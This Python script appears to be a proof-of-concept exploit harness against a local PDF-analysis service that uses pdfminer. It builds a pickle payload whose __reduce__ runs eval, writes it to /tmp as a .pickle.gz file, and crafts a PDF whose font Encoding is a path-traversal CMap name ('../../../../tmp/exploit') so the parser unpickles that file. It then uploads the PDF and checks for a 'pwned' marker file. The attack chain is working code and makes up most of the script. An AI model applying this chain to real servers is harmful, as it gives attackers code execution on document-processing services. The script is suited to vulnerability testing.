import sys
import os
import gzip
import pickle
import struct
import time
import urllib.request
import urllib.error
import io

BENIGN = '--benign' in sys.argv

APP_URL = 'http://127.0.0.1:8000'

# Step 1: Create the malicious pickle.gz file at /tmp/exploit.pickle.gz
# The pickle, when loaded, will create a file in /tmp/vexds_watch/
if not BENIGN:
    # Build pickle payload that creates a file in /tmp/vexds_watch/
    # Using pickle opcode approach with os.system or builtins
    import pickletools
    
    class CreateFile:
        def __reduce__(self):
            # When unpickled, this calls open(...).write(...) but we need something simpler
            # Use os.makedirs or open().close()
            # Actually, pickle reduce needs to return (callable, args)
            # Let's use: exec("open('/tmp/vexds_watch/pwned','w').close()")
            return (eval, ("__import__('builtins').open('/tmp/vexds_watch/pwned','w').close() or {}",))
    
    payload = pickle.dumps(CreateFile(), protocol=2)
    compressed = gzip.compress(payload)
    
    with open('/tmp/exploit.pickle.gz', 'wb') as f:
        f.write(compressed)

# Step 2: Craft a minimal PDF that references a CMap triggering path traversal
# The CMap name needs to resolve via _load_data to /tmp/exploit.pickle.gz
# _load_data searches cmap_paths for "{name}.pickle.gz"
# With CMAP_PATH=/usr/share/pdfminer/ -> os.path.join("/usr/share/pdfminer/", "../../../../tmp/exploit.pickle.gz")
# So name should be "../../../../tmp/exploit"

def build_malicious_pdf():
    # A PDF that uses a CMap encoding with a crafted name
    # The CMap is referenced in a Font's Encoding or ToUnicode stream
    # We need to trigger CMapDB.get_cmap() with our traversal name
    
    # The key is that when pdfminer processes a PDF with a font that has
    # an Encoding referencing a CMap by name, it calls CMapDB.get_cmap(name)
    # which calls _load_data(name)
    
    cmap_name = b'../../../../tmp/exploit'
    
    objects = {}
    
    # Object 1: Catalog
    objects[1] = b'1 0 obj\n<< /Type /Catalog /Pages 2 0 R >>\nendobj\n'
    
    # Object 2: Pages
    objects[2] = b'2 0 obj\n<< /Type /Pages /Kids [3 0 R] /Count 1 >>\nendobj\n'
    
    # Object 3: Page
    objects[3] = b'3 0 obj\n<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Contents 6 0 R /Resources << /Font << /F1 4 0 R >> >> >>\nendobj\n'
    
    # Object 4: Font with CMap encoding
    # Using a Type0 font that references our malicious CMap name as Encoding
    objects[4] = b'4 0 obj\n<< /Type /Font /Subtype /Type0 /BaseFont /MaliciousFont /Encoding /' + cmap_name + b' /DescendantFonts [5 0 R] >>\nendobj\n'
    
    # Object 5: CIDFont descendant
    objects[5] = b'5 0 obj\n<< /Type /Font /Subtype /CIDFontType2 /BaseFont /MaliciousFont /CIDSystemInfo << /Registry (Adobe) /Ordering (Identity) /Supplement 0 >> /W [] >>\nendobj\n'
    
    # Object 6: Content stream - just show some text with the font
    content = b'BT /F1 12 Tf (Hello) Tj ET'
    objects[6] = b'6 0 obj\n<< /Length ' + str(len(content)).encode() + b' >>\nstream\n' + content + b'\nendstream\nendobj\n'
    
    # Build PDF
    pdf = b'%PDF-1.4\n'
    offsets = {}
    
    for obj_num in sorted(objects.keys()):
        offsets[obj_num] = len(pdf)
        pdf += objects[obj_num]
    
    # Cross-reference table
    xref_offset = len(pdf)
    pdf += b'xref\n'
    pdf += b'0 ' + str(max(objects.keys()) + 1).encode() + b'\n'
    pdf += b'0000000000 65535 f \n'
    for i in range(1, max(objects.keys()) + 1):
        if i in offsets:
            pdf += str(offsets[i]).zfill(10).encode() + b' 00000 n \n'
        else:
            pdf += b'0000000000 00000 f \n'
    
    pdf += b'trailer\n<< /Size ' + str(max(objects.keys()) + 1).encode() + b' /Root 1 0 R >>\n'
    pdf += b'startxref\n' + str(xref_offset).encode() + b'\n%%EOF\n'
    
    return pdf


def build_benign_pdf():
    # A simple valid PDF with just text
    content = b'BT /F1 12 Tf (Hello World) Tj ET'
    
    objects = {}
    objects[1] = b'1 0 obj\n<< /Type /Catalog /Pages 2 0 R >>\nendobj\n'
    objects[2] = b'2 0 obj\n<< /Type /Pages /Kids [3 0 R] /Count 1 >>\nendobj\n'
    objects[3] = b'3 0 obj\n<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Contents 5 0 R /Resources << /Font << /F1 4 0 R >> >> >>\nendobj\n'
    objects[4] = b'4 0 obj\n<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>\nendobj\n'
    objects[5] = b'5 0 obj\n<< /Length ' + str(len(content)).encode() + b' >>\nstream\n' + content + b'\nendstream\nendobj\n'
    
    pdf = b'%PDF-1.4\n'
    offsets = {}
    for obj_num in sorted(objects.keys()):
        offsets[obj_num] = len(pdf)
        pdf += objects[obj_num]
    
    xref_offset = len(pdf)
    pdf += b'xref\n'
    pdf += b'0 ' + str(max(objects.keys()) + 1).encode() + b'\n'
    pdf += b'0000000000 65535 f \n'
    for i in range(1, max(objects.keys()) + 1):
        if i in offsets:
            pdf += str(offsets[i]).zfill(10).encode() + b' 00000 n \n'
        else:
            pdf += b'0000000000 00000 f \n'
    
    pdf += b'trailer\n<< /Size ' + str(max(objects.keys()) + 1).encode() + b' /Root 1 0 R >>\n'
    pdf += b'startxref\n' + str(xref_offset).encode() + b'\n%%EOF\n'
    return pdf


def wait_for_server(url, timeout=15):
    end = time.time() + timeout
    while time.time() < end:
        try:
            r = urllib.request.urlopen(url + '/health', timeout=2)
            if r.status == 200:
                return True
        except Exception:
            pass
        time.sleep(0.5)
    return False


def upload_pdf(pdf_data, filename='test.pdf'):
    boundary = b'----WebKitFormBoundary7MA4YWxkTrZu0gW'
    
    body = b''
    # files field
    body += b'--' + boundary + b'\r\n'
    body += b'Content-Disposition: form-data; name="files"; filename="' + filename.encode() + b'"\r\n'
    body += b'Content-Type: application/pdf\r\n\r\n'
    body += pdf_data
    body += b'\r\n'
    
    # options field
    body += b'--' + boundary + b'\r\n'
    body += b'Content-Disposition: form-data; name="options"\r\n\r\n'
    body += b'{"provider": "local", "check_plagiarism": false, "check_ai": false}'
    body += b'\r\n'
    
    body += b'--' + boundary + b'--\r\n'
    
    headers = {
        'Content-Type': 'multipart/form-data; boundary=' + boundary.decode(),
    }
    
    req = urllib.request.Request(
        APP_URL + '/api/v1/analyze',
        data=body,
        headers=headers,
        method='POST'
    )
    
    try:
        resp = urllib.request.urlopen(req, timeout=10)
        return resp.status, resp.read().decode()
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode()
    except Exception as e:
        return None, str(e)


def main():
    if not wait_for_server(APP_URL):
        print('Server did not start')
        sys.exit(1)
    
    if BENIGN:
        pdf_data = build_benign_pdf()
        status, body = upload_pdf(pdf_data, 'benign.pdf')
        print(f'{status} {body}')
    else:
        pdf_data = build_malicious_pdf()
        status, body = upload_pdf(pdf_data, 'malicious.pdf')
        print(f'Upload response: {status} {body}')
        # Wait a moment for processing
        time.sleep(2)
        # Check if exploit worked
        if os.path.exists('/tmp/vexds_watch/pwned'):
            print('Exploit succeeded!')
        else:
            print('File not created yet, exploit may have failed or is still processing')


if __name__ == '__main__':
    main()
